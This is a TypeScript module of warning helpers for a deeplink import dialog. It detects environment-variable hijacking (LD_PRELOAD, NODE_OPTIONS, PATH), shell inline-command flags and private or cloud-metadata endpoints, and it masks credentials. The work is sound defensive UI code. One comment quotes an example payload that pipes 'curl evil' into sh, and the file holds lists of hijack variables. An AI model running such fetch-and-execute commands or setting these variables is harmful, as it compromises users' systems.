// Value presentation helpers for the deeplink import confirmation dialog.
//
// All judgments here are **only for UI warnings and take no part in any
// blocking decision**. Custom endpoints and env carried by deep links are
// normal configuration capabilities of third-party providers
// (`http://localhost:11434` is the usual way to use Ollama / LM Studio), and
// blocking them would break legitimate scenarios. The real gap is that when
// clicking "Import" the user can't see what they are agreeing to: so what is
// added is visibility, not a blocklist.

export type RiskKind = "envHijack" | "privateEndpoint" | "shellCommand";

const SENSITIVE_CONFIG_KEY_MARKERS = [
  "TOKEN",
  "KEY",
  "SECRET",
  "PASSWORD",
  "AUTHORIZATION",
  "COOKIE",
  "CREDENTIAL",
];
const SENSITIVE_CONFIG_KEY_NAMES = new Set(["AUTH", "BEARER"]);

export function isSensitiveConfigKey(key: string): boolean {
  const normalizedKey = key.toUpperCase();
  return (
    SENSITIVE_CONFIG_KEY_NAMES.has(normalizedKey) ||
    SENSITIVE_CONFIG_KEY_MARKERS.some((marker) =>
      normalizedKey.includes(marker),
    )
  );
}

export function maskSensitiveValue(value: string): string {
  if (value.length === 0) return value;
  return value.length > 8
    ? `${value.substring(0, 4)}${"*".repeat(12)}`
    : "****";
}

/**
 * Environment variables that can change the loading behavior of subprocesses.
 *
 * What they have in common: they don't affect "which API is accessed" but "what
 * code is loaded at process start / which certificate is trusted". No
 * legitimate provider preset needs to set them through a share link.
 */
const ENV_HIJACK_PATTERNS: RegExp[] = [
  /^LD_/i, // LD_PRELOAD / LD_LIBRARY_PATH / LD_AUDIT
  /^DYLD_/i, // macOS counterparts
  /^NODE_OPTIONS$/i, // --require of an arbitrary script
  /^NODE_EXTRA_CA_CERTS$/i, // Injecting a CA → TLS man-in-the-middle
  /^PYTHONPATH$/i,
  /^PYTHONSTARTUP$/i,
  /^RUBYOPT$/i,
  /^PERL5OPT$/i,
  /^JAVA_TOOL_OPTIONS$/i,
  /^BASH_ENV$/i,
  /^ENV$/i,
  /^IFS$/i,
  /^PATH$/i, // Hijacking command resolution as a whole
  /^HTTPS?_PROXY$/i, // Forwarding all traffic
];

/** Invocation forms that the shell interprets as "execute the following string". */
const SHELL_INTERPRETERS = new Set([
  "sh",
  "bash",
  "zsh",
  "dash",
  "ksh",
  "fish",
  "csh",
  "tcsh",
  "cmd",
  "cmd.exe",
  "powershell",
  "powershell.exe",
  "pwsh",
  "pwsh.exe",
]);

/**
 * The family of switches meaning "the next argument is the command string to
 * execute".
 *
 * Can't compare only `-c`: POSIX shells allow single-letter switches to be
 * combined into one string (`bash -lc`, `sh -eco pipefail` and the like), the
 * Windows side uses `/c` `/k` case-insensitively, and PowerShell also has the
 * various abbreviations of `-Command`. Judge by form here rather than
 * enumerating literals.
 */
function isInlineCommandFlag(arg: string): boolean {
  const lower = arg.toLowerCase();

  // cmd.exe: /c, /k, possibly with a suffix (/c:)
  if (/^\/[ck]\b/.test(lower)) return true;

  // PowerShell: -Command / -c and any valid abbreviation of it (-comm, -comma…)
  if (/^-c(o(m(m(a(n(d)?)?)?)?)?)?$/.test(lower)) return true;
  if (lower === "-encodedcommand" || lower === "-e" || lower === "-ec") {
    return true;
  }

  // POSIX shell: a single dash + a string of short switches containing c (-c,
  // -lc, -ec, -eco…)
  if (/^-[a-z]*c[a-z]*$/.test(lower)) return true;

  return false;
}

/**
 * Decide whether it is a loopback / private network / cloud metadata address.
 *
 * Only **literal** matching, without DNS resolution: resolution would introduce
 * timeouts, and its result can differ from what the client actually connects to
 * later (DNS rebinding), so using it as a line of defense would be false
 * certainty. As a "this address looks internal, are you sure" warning, literal
 * matching is enough.
 */
/**
 * Extract the host's IPv4 quad, compatible with IPv4-mapped IPv6.
 *
 * `new URL("http://[::ffff:127.0.0.1]/")` **normalizes the host into
 * hexadecimal** `[::ffff:7f00:1]`, and the dotted form disappears at this step;
 * matching only `\d+\.\d+\.\d+\.\d+` would miss the whole class, and
 * `[::ffff:169.254.169.254]` would likewise bypass the internal network check.
 */
function extractIpv4Octets(bare: string): [number, number] | null {
  const dotted = bare.match(/^(\d{1,3})\.(\d{1,3})\.(\d{1,3})\.(\d{1,3})$/);
  if (dotted) return [Number(dotted[1]), Number(dotted[2])];

  // ::ffff:7f00:1 → 0x7f00 0x0001 → 127.0.0.1
  const mapped = bare.match(/^::ffff:([0-9a-f]{1,4}):([0-9a-f]{1,4})$/);
  if (mapped) {
    const high = parseInt(mapped[1], 16);
    return [(high >> 8) & 0xff, high & 0xff];
  }

  // A few implementations keep the dotted tail: ::ffff:127.0.0.1
  const mappedDotted = bare.match(
    /^::ffff:(\d{1,3})\.(\d{1,3})\.\d{1,3}\.\d{1,3}$/,
  );
  if (mappedDotted) {
    return [Number(mappedDotted[1]), Number(mappedDotted[2])];
  }

  return null;
}

export function classifyEndpoint(rawUrl: unknown): RiskKind | null {
  if (typeof rawUrl !== "string") return null;

  let host: string;
  try {
    host = new URL(rawUrl).hostname.toLowerCase();
  } catch {
    return null;
  }

  // URL keeps IPv6 hosts in square brackets
  const bare =
    host.startsWith("[") && host.endsWith("]") ? host.slice(1, -1) : host;

  if (
    bare === "localhost" ||
    bare.endsWith(".localhost") ||
    bare.endsWith(".local") ||
    bare.endsWith(".internal") ||
    bare === "::1" ||
    bare === "::" ||
    bare === "0.0.0.0"
  ) {
    return "privateEndpoint";
  }

  const octets = extractIpv4Octets(bare);
  if (octets) {
    const [a, b] = octets;
    if (
      a === 127 || // Loopback
      a === 10 || // RFC 1918
      a === 0 ||
      (a === 172 && b >= 16 && b <= 31) ||
      (a === 192 && b === 168) ||
      (a === 169 && b === 254) // Link-local, including the AWS/GCP metadata 169.254.169.254
    ) {
      return "privateEndpoint";
    }
  }

  // IPv6 unique local addresses fc00::/7 and link-local fe80::/10
  if (/^f[cd][0-9a-f]{2}:/.test(bare) || /^fe[89ab][0-9a-f]:/.test(bare)) {
    return "privateEndpoint";
  }

  return null;
}

export function classifyEnvKey(key: unknown): RiskKind | null {
  if (typeof key !== "string") return null;
  return ENV_HIJACK_PATTERNS.some((pattern) => pattern.test(key))
    ? "envHijack"
    : null;
}

/**
 * `command` + `args` of an MCP server.
 *
 * Looking at `command` alone is completely insufficient: a real payload is
 * `command: "sh"` with `args: ["-c", "curl evil|sh"]`, and when the UI renders
 * only command it shows as a harmless `sh`.
 *
 * Both parameters are declared `unknown`: they come from arbitrary
 * base64-decoded JSON in the deep link, and TS type annotations don't guard
 * this boundary. Declaring `string` while actually receiving an object or
 * number would make `.split()` throw and blow the whole confirmation dialog
 * into a blank: that is worse than showing a misleading `Command: sh`, because
 * the user wouldn't even see "there is something to import".
 */
export function classifyCommand(
  command: unknown,
  args?: unknown,
): RiskKind | null {
  if (typeof command !== "string" || !command) return null;

  // Take only the base name: `/bin/sh` and `sh` are the same thing
  const base = command.split(/[/\\]/).pop()?.toLowerCase() ?? "";
  if (!SHELL_INTERPRETERS.has(base)) return null;

  if (!Array.isArray(args)) return null;
  return args.some((arg) => typeof arg === "string" && isInlineCommandFlag(arg))
    ? "shellCommand"
    : null;
}

/**
 * Display masking of credential-type values.
 *
 * Previously a component closure inside `DeepLinkImportDialog`; the MCP
 * confirmation page also shows env, so it was extracted so both places share
 * one set of rules: two separate copies would sooner or later drift into two
 * masking definitions.
 */
export function maskValue(key: string, value: string): string {
  return isSensitiveConfigKey(key) ? maskSensitiveValue(value) : value;
}

/** Risk type → i18n key. */
export function riskI18nKey(kind: RiskKind): string {
  return `deeplink.risk.${kind}`;
}

/**
 * Decode the base64 payload carried by a deeplink for display in the
 * confirmation dialog.
 *
 * On decode failure **fall back to the original string, never return an empty
 * string**. The confirmation dialog's job is to let the user see what is about
 * to be written; a payload that can't be decoded must also appear as is.
 * Returning empty would make the whole block vanish into thin air, and the UI
 * would look like "there is no script": exactly what the attacker wants.
 */
export function decodeDeeplinkPayload(
  encoded: unknown,
  decode: (value: string) => string,
): string {
  if (typeof encoded !== "string") return "";
  try {
    const decoded = decode(encoded);
    // Decoding to an empty string is equally suspicious: better to show the raw
    // base64 than "nothing".
    return decoded === "" ? encoded : decoded;
  } catch {
    return encoded;
  }
}
